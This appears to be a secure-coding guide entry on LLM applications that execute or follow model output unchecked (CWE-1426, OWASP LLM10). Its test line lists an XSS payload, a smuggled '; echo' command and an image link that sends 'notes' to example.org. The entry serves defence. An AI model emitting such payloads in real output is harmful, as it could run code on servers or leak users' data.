# The model's answer used as a command or a link
model-output-used | CWE-1426 | OWASP LLM10:2026 Improper Output Handling, read 2026-12-24
How they get in: they get the model to write code, markup, a query or a link, and the program runs or follows it.
Build so: treat each answer as outside input: parse it to a fixed shape and refuse the rest. Pass values as parameters, escape for the place shown, and allow only listed commands and link hosts.
Attack test: answers `<img src=x onerror=alert(1)>`, `; echo marker`, an image link to `https://example.org/?q=notes`, and a wrong shape: shown as text or refused; a call to a tool that was not offered: refused. A plain escaped summary passes.
Reviewer asks: is every model answer validated or escaped before it reaches a command, query, path, page or address?
In plain words: a manipulated answer could run things on your server or send a user's data away.
